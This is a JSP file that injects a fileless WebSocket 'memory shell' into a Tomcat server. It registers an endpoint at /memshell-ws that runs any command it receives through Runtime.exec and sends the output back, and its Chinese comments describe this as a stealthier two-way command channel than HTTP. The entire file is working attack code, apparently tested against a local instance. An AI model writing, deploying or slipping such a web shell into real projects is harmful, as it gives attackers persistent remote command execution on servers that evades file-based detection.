<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import="javax.servlet.*" %>
<%@ page import="javax.servlet.http.*" %>
<%@ page import="java.lang.reflect.Field" %>
<%@ page import="org.apache.catalina.core.ApplicationContext" %>
<%@ page import="org.apache.catalina.core.StandardContext" %>
<%!
    // ============ 恶意 WebSocket 端点（Tomcat 的 WebSocket 内存马） ============
    // 原理：利用 Tomcat 内置的 WebSocket 支持（javax.websocket），
    // 通过 ServerContainer 动态注册一个 WebSocket 端点，作为双向命令通道。
    public class MemSocketEndpoint extends javax.websocket.Endpoint {
        private javax.websocket.Session session;
        @Override
        public void onOpen(javax.websocket.Session session, javax.websocket.EndpointConfig config) {
            this.session = session;
            session.addMessageHandler(new javax.websocket.MessageHandler.Whole<String>() {
                @Override
                public void onMessage(String cmd) {
                    try {
                        Process p = Runtime.getRuntime().exec(cmd);
                        java.io.BufferedReader r = new java.io.BufferedReader(
                            new java.io.InputStreamReader(p.getInputStream()));
                        StringBuffer sb = new StringBuffer();
                        String l;
                        while ((l = r.readLine()) != null) sb.append(l).append("\n");
                        session.getBasicRemote().sendText(sb.toString());
                    } catch (Exception e) {
                        try { session.getBasicRemote().sendText("ERR: " + e.getMessage()); }
                        catch (Exception ignored) {}
                    }
                }
            });
        }
        @Override public void onClose(javax.websocket.Session session, javax.websocket.CloseReason closeReason) {}
        @Override public void onError(javax.websocket.Session session, Throwable thr) {}
    }
%>
<%
    // ============ WebSocket 内存马注入 ============
    // 借助 ServletContext 的 javax.websocket.server.ServerContainer 动态注册端点
    try {
        javax.websocket.server.ServerContainer container =
            (javax.websocket.server.ServerContainer) request.getServletContext()
                .getAttribute("javax.websocket.server.ServerContainer");

        if (container == null) {
            out.print("❌ 当前容器不支持 WebSocket（Tomcat 9 + ws 依赖才可用）");
            return;
        }

        MemSocketEndpoint endpoint = new MemSocketEndpoint();
        container.addEndpoint(
            javax.websocket.server.ServerEndpointConfig.Builder
                .create(MemSocketEndpoint.class, "/memshell-ws")
                .build());

        out.print("✅ WebSocket 内存马注入成功！<br>");
        out.print("连接方式: <b>ws://localhost:8888/memshell/memshell-ws</b><br>");
        out.print("连接后发送任意 shell 命令即可回显（比 HTTP 更隐蔽的双向通道）");
    } catch (Throwable t) {
        out.print("❌ 注入失败: " + t.getMessage());
        t.printStackTrace(new java.io.PrintWriter(out));
    }
%>
